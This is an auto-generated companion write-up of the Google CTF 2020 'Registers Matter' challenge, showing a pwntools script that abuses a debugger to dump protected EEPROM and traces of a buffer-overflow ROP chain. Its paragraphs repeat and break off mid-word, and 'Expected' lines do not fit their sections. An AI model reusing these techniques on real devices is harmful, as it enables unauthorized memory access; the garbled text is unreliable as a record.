# Google CTF - Registers Matter (347pt / 12 solves)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5553EC789D523191`
> Repository: p4-team/ctf
> Original path: 2020-08-22-google-ctf/registers_matter/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2020-08-22-google-ctf/registers_matter/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** 2020 08 22 Google CTF
**Difficulty:** 

## Description

We quickly realised that debugger.py was a helpful client, allowing to interact with the server via simple text-based protocol. Client provided nice interface for debugging facilities (e.g. pretty-printing register info). After connecting to the server, we've been asked to enter one of 2 modes: debug - which starts application in debug mode, accepting debugger commands like adding breakpoints, reading/modifying registers and stepping through instructions challenge - in which the flag was available, but without access to debugger After running the application, it shows a menu and asks for a command:

## Concept

We quickly realised that debugger.py was a helpful client, allowing to interact with the server via simple text-based protocol. Client provided nice interface for debugging facilities (e.g. pretty-printing register info). After connecting to the server, we've been asked to enter one of 2 modes: debug - which starts application in debug mode, accepting debugger commands like adding breakpoints, reading/modifying registers and stepping through instructions challenge - in which the flag was available, but without access to debugger After running the application, it shows a menu and asks for a command:

## Objective

Reproduce the documented solution for Google CTF - Registers Matter (347pt / 12 solves) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Investigating the `debugger.py
- 1.1 Reading EEPROM
- 1.1 Reading EEPROM (command 2)
- 1.2. Magic function

## Tools

python, pwntools, strings

## Phases

### analysis: 1. Investigating the `debugger.py`

We quickly realised that debugger.py was a helpful client, allowing to interact with the server via simple text-based protocol. Client provided nice interface for debugging facilities (e.g. pretty-printing register info). After connecting to the server, we've been asked to enter one of 2 modes: debug - which starts application in debug mode, accepting debugger commands like adding breakpoints, reading/modifying registers and stepping through instructions challenge - in which the flag was availab

Documented artifact:
Menu:
1. Read the EEPROM
2. Magic function
0. Exit
Choice (do not enter more than 5 chars):

### analysis: 1.1 Reading EEPROM

First command asks for starting sector and number of sectors to read. Unfortunately, there comes the first limitation: we're able to read only 0x800-0x1000 region. After choosing lower sector number, we're getting an error message: This suggests that flag is contained in the lower part of EEPROM memory. The higher part contains only Hello there! string with other bytes zeroed.

Documented artifact:
Menu:
1. Read from EEPROM
2. Magic function
0. Exit
Choice (do not enter more than 5 chars): 1
Enter start sector (16-31, 0 to exit): 1
### DENIED: access to software-protected area!

### analysis: 1.1 Reading EEPROM (command 2)

First command asks for starting sector and number of sectors to read. Unfortunately, there comes the first limitation: we're able to read only 0x800-0x1000 region. After choosing lower sector number, we're getting an error message: This suggests that flag is contained in the lower part of EEPROM memory. The higher part contains only Hello there! string with other bytes zeroed.

Documented artifact:
Enter start sector (16-31, 0 to exit): 16
Enter number of sectors to read (1-16): 16
=== EEPROM dump (0x800 - 0x1000) ===
0800: 48 65 6C 6C 6F 20 74 68  65 72 65 21 00 00 00 00  |  Hello there!....
0810: 00 00 00 00 00 00 00 00  00 00 00 00 00 00 00 00  |  ................
0820: 00 00 00 00 00 00 00 00  00 00 00 00 00 00 00 00  |  ................
0FF0: 00 00 00 00 00 00 00 00  00 00 00 00 00 00 00 00  |  ................

### analysis: 1.2. Magic function

Second command asks for two "Magic component" numbers A and B. Output seemed to depend mostly on the first component value, showing one of three response variants.

Documented artifact:
Menu:
1. Read from EEPROM
2. Magic function
0. Exit
Choice (do not enter more than 5 chars): 2
Enter Magic component number A and then B:
0
1
Wheee: 0, 1!

Enter Magic component number A and then B:
1
2
No magic for 1, 2 :(

Enter Magic component number A and then B:
2
2
You are not a Wizard for Real magic of 2, 2 :(

**Expected:** Output seemed to depend mostly on the first component value, showing one of three response variants.

### analysis: 1.3. Debugger

After choosing debugger mode in the first menu, we're getting simple debugger shell. Debugger allows to set breakpoints, single-stepping, reading/modifying the registers and turning on the "trace" mode which prints processor state after each instruction. Let's turn on the trace. After short time we're getting the input reading loop: Machine underneath uses 32 general purpose registers (8-bit gp0-31 and 24-bit gp32), stack pointer sp, flag register flg, program counter pc and unlabeled register k

Documented artifact:
Please choose mode of operation:
 D - debug session
 C - challenge mode
Choice: D
DBG> help
Available commands:
  step [COUNT]
  input STR
  cont
  trace
  pause SECS
  reg [ ] ... [ ]
  break [delete|toggle N] | [ADDR]
  write RAW-COMMAND
  quit|exit

**Expected:** shows three bytes from stack: sp-1, sp and sp+1.

### analysis: 1.3. Debugger (command 2)

After choosing debugger mode in the first menu, we're getting simple debugger shell. Debugger allows to set breakpoints, single-stepping, reading/modifying the registers and turning on the "trace" mode which prints processor state after each instruction. Let's turn on the trace. After short time we're getting the input reading loop: Machine underneath uses 32 general purpose registers (8-bit gp0-31 and 24-bit gp32), stack pointer sp, flag register flg, program counter pc and unlabeled register k

Documented artifact:
pc = 00014A  gp0 = 20   gp1 = 00   gp2 = 00   gp3 = 00   gp4 = 00   gp5 = 00   gp6 = 00   gp7 = 00
 sp = 1DCA    gp8 = 00   gp9 = 00  gp10 = 00  gp11 = 00  gp12 = DE  gp13 = 1D  gp14 = 00  gp15 = 02
flg = 80     gp16 = DE  gp17 = 1D  gp18 = 03  gp19 = 00  gp20 = 00  gp21 = 02  gp22 = 00  gp23 = 04
00000001F9E2 gp24 = 01  gp25 = 02  gp26 = 00  gp27 = 02  gp28 = 00  gp29 = 02  gp30 = 9B  gp31 = 00  gp32 = 000006

 pc = 00014A  gp0 = 20   gp1 = 00   gp2 = 00   gp3 = 00   gp4 = 00   gp5 = 00   gp6 = 00   gp7 = 00
 sp = 1DCA    gp8 = 00   gp9 = 00  gp10 = 00  gp11 = 00  gp12 = DE  gp13 = 1D  gp14 = 00  gp15 = 02
flg = 80     gp16 = DE  gp17 = 1D  gp18 = 03  gp19 = 00  gp20 = 00  gp21 = 02  gp22 = 00  gp23 = 04
00000001F9E2 gp24 = 01  gp25 = 02  gp26 = 00  gp27 = 02  gp28 = 00  gp29 = 02  gp30 = 9B  gp31 = 00  gp32 = 000006

...

**Expected:** shows three bytes from stack: sp-1, sp and sp+1.

### exfiltration: 2. Dumping EEPROM

By analyzing a trace, we found two points that seemed nice for putting a breakpoint: 0x14a when application waits for input 0x12c when application sends output character Debugger allows us to change the value of gp registers, so let's find the actual "EEPROM read" operation. We've used breakpoints above to automate the interaction with server and trace it only during the actual command execution. First, we've looked for instruction that puts "Hello there!" subsequent bytes to the registers (load

Documented artifact:
PC=000778 SP=1DE3 FLAGS=20
REGS=20,00,00,00,00,00,00,00,00,00,00,00,17,04,FA,1D,E3,03,03,00,00,00,00,00,E3,03,D6,00,00,00,E3,03,001DEA
PC=00077A SP=1DE3 FLAGS=20
REGS=20,00,00,00,00,00,00,00,00,00,00,00,17,04,FA,1D,E3,03,03,00,00,00,00,00,4D,03,D6,00,00,00,E4,03,001DEA
                                                                             ^^
--
PC=000778 SP=1DE3 FLAGS=22
REGS=20,00,00,00,00,00,00,00,00,00,00,00,17,04,FA,1D,E4,03,03,00,00,00,00,02,00,00,00,02,00,00,E4,03,CA1DEA
PC=00077A SP=1DE3 FLAGS=22
REGS=20,00,00,00,00,00,00,00,00,00,00,00,17,04,FA,1D,E4,03,03,00,00,00,00,02,65,00,00,02,00,00,E5,03,CA1DEA
                                                                             ^^
--
PC=000778 SP=1DE3 FLAGS=22
REGS=20,00,00,00,00,00,00,00,00,00,00,00,17,04,FA,1D,E5,03,03,00,00,00,00,02,00,00,00,02,00,00,E5,03,CA1DEA
PC=00077A SP=1DE3 FLAGS=22
REGS=20,00,00,00,00,00,00,00,00,00,00,00,17,04,FA,1D,E5,03,03,00,00,00,00,02,6E,00,00,02,00,00,E6,03,CA1DEA

**Expected:** output character Debugger allows us to change the value of gp registers, so let's find the actual "EEPROM read" operation.

### exfiltration: 2. Dumping EEPROM (command 2)

By analyzing a trace, we found two points that seemed nice for putting a breakpoint: 0x14a when application waits for input 0x12c when application sends output character Debugger allows us to change the value of gp registers, so let's find the actual "EEPROM read" operation. We've used breakpoints above to automate the interaction with server and trace it only during the actual command execution. First, we've looked for instruction that puts "Hello there!" subsequent bytes to the registers (load

```python
def read_from_addr(addr, len):
    buf = []
    r = remote("registers.2020.ctfcompetition.com", 1337)
    # Enter debugger
    r.recvuntil("&M")
    r.sendline("&D")
    # Set breakpoint at 778
    r.sendline("*B+%04X" % 0x778)
    for l in range(len):
        memaddr = addr + l
        # Continue
        r.sendline("*C")
        # Wait for hit
        r.recvuntil("*B|0001")
        r.sendline(zero_regs + ",30=%04X,31=%04X$" % (memaddr & 0xff, (memaddr >> 8) & 0xff))
        r.sendline("*S")
        regs = r.recvuntil("$")
        memread = int(regs.split("|")[1].split(",")[28], 16)
        buf.append(chr(memread))  
        print(hex(memaddr), chr(memread), regs)  
    r.close()
    return ''.join(buf)
```

**Expected:** output character Debugger allows us to change the value of gp registers, so let's find the actual "EEPROM read" operation.

### exfiltration: 2. Dumping EEPROM (command 3)

By analyzing a trace, we found two points that seemed nice for putting a breakpoint: 0x14a when application waits for input 0x12c when application sends output character Debugger allows us to change the value of gp registers, so let's find the actual "EEPROM read" operation. We've used breakpoints above to automate the interaction with server and trace it only during the actual command execution. First, we've looked for instruction that puts "Hello there!" subsequent bytes to the registers (load

Documented artifact:
\x00\x00\x00\x00\x92\x00\x00\x00\x00\x00heee: %d, %d!
\x00o magic for %d, %d :(
\x00== EEPROM dump (0x%02X - 0x%02X) ===
\x00## ERROR: read beyond flash boundaries
\x0002X \x00|  \x00%04X: \x00ou are not a Wizard for Real magic of %d, %d :(
\x00nter start sector (16-31, 0 to exit): \x00-> wrong start sector number\x00## DENIED: access to software-protected area!\x00nter number of sectors to read (1-16): \x00-> wrong sectors number\x00-> read beyound flash boundaries\x00nter Magic component number A and then B:\x00nknown choice.\x00enu:\x00. Read from EEPROM\x00. Magic function\x00. Exit\x00hoice (do not enter more than 5 chars): \x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x0

**Expected:** output character Debugger allows us to change the value of gp registers, so let's find the actual "EEPROM read" operation.

### analysis: 3. Analysing magic function

Fortunately, magic function was vulnerable to the most simple buffer overflow. By inputting a lot of AAAAAAAAAAAAAAAAAA we noticed that PC register got changed. Moreover, we could control the stack. We are controlling the PC (doubled value from stack is loaded to PC) and gp28:gp29 are already set to the values from stack! Unfortunately, we can't control the section count gp24:gp25 which is set to zero. This immediately suggested a ROP chain. We have a good place to jump to (@0x466) but we need t

Documented artifact:
pc = 00022C  gp0 = A0   gp1 = 00   gp2 = 00   gp3 = 00   gp4 = 00   gp5 = 00   gp6 = 00   gp7 = 00
 sp = 1DE6    gp8 = 00   gp9 = 00  gp10 = 00  gp11 = 00  gp12 = 17  gp13 = 04  gp14 = FA  gp15 = 1D
flg = A0     gp16 = 00  gp17 = 04  gp18 = 35  gp19 = 00  gp20 = 00  gp21 = 02  gp22 = 00  gp23 = 04
00000002E18E gp24 = 00  gp25 = 00  gp26 = 00  gp27 = 02  gp28 = E5  gp29 = 65  gp30 = E1  gp31 = 1D  gp32 = 656565

 pc = 00022E  gp0 = A0   gp1 = 00   gp2 = 00   gp3 = 00   gp4 = 00   gp5 = 00   gp6 = 00   gp7 = 00
 sp = 1DE7    gp8 = 00   gp9 = 00  gp10 = 00  gp11 = 00  gp12 = 17  gp13 = 04  gp14 = FA  gp15 = 1D
flg = A0     gp16 = 00  gp17 = 04  gp18 = 35  gp19 = 00  gp20 = 00  gp21 = 02  gp22 = 00  gp23 = 04
00000002E18F gp24 = 00  gp25 = 00  gp26 = 00  gp27 = 02  gp28 = 65  gp29 = 65  gp30 = E1  gp31 = 1D  gp32 = 656565

 pc = CACACA  gp0 = A0   gp1 = 00   gp2 = 00   gp3 = 00   gp4 = 00   gp5 = 00   gp6 = 00   gp7 = 00
 sp = 1DEA    gp8 = 00   gp9 = 00  gp10 = 00

**Expected:** returns at 0xCD8 without overwriting crucial registers.

### analysis: 3. Analysing magic function (command 2)

Fortunately, magic function was vulnerable to the most simple buffer overflow. By inputting a lot of AAAAAAAAAAAAAAAAAA we noticed that PC register got changed. Moreover, we could control the stack. We are controlling the PC (doubled value from stack is loaded to PC) and gp28:gp29 are already set to the values from stack! Unfortunately, we can't control the section count gp24:gp25 which is set to zero. This immediately suggested a ROP chain. We have a good place to jump to (@0x466) but we need t

Documented artifact:
000228 SP 1DDF => 1DE5
       REG 36 0F4242$ => 424242
00022A SP 1DE5 => 1DE6
       REG 33 1D => 42
       REG 36 424242 => 424200
00022C SP 1DE6 => 1DE7
       REG 32 E5 => 42
       REG 36 424200 => 420005
00022E REG 36 420005 => D54142
       RET stack size 0x3

**Expected:** returns at 0xCD8 without overwriting crucial registers.

### analysis: 3. Analysing magic function (command 3)

Fortunately, magic function was vulnerable to the most simple buffer overflow. By inputting a lot of AAAAAAAAAAAAAAAAAA we noticed that PC register got changed. Moreover, we could control the stack. We are controlling the PC (doubled value from stack is loaded to PC) and gp28:gp29 are already set to the values from stack! Unfortunately, we can't control the section count gp24:gp25 which is set to zero. This immediately suggested a ROP chain. We have a good place to jump to (@0x466) but we need t

Documented artifact:
000CCE
        modified REG 28 01 => 59

000CD0
        modified SP 1DB3 => 1DB4
        modified REG 33 00 => 1D
        modified REG 36 5B1DBA => 1DBA1D

000CD2
        modified SP 1DB4 => 1DB5
        modified REG 32 59 => BA
        modified REG 36 1DBA1D => BA1DE2

000CD4
        modified SP 1DB5 => 1DB6
        modified REG 21 02 => 1D
        modified REG 36 BA1DE2 => 1DE200

000CD6
        modified SP 1DB6 => 1DB7
        modified REG 20 00 => E2
        modified REG 36 1DE200 => E20004

000CD8
        modified SP 1DB7 => 1DBA
        modified REG 36 E20004 => 1A065B
        JMP 000CD8 => 000834

**Expected:** returns at 0xCD8 without overwriting crucial registers.

## Source

- Repository: `p4-team/ctf`
- Path: `2020-08-22-google-ctf/registers_matter/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2020-08-22-google-ctf/registers_matter/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
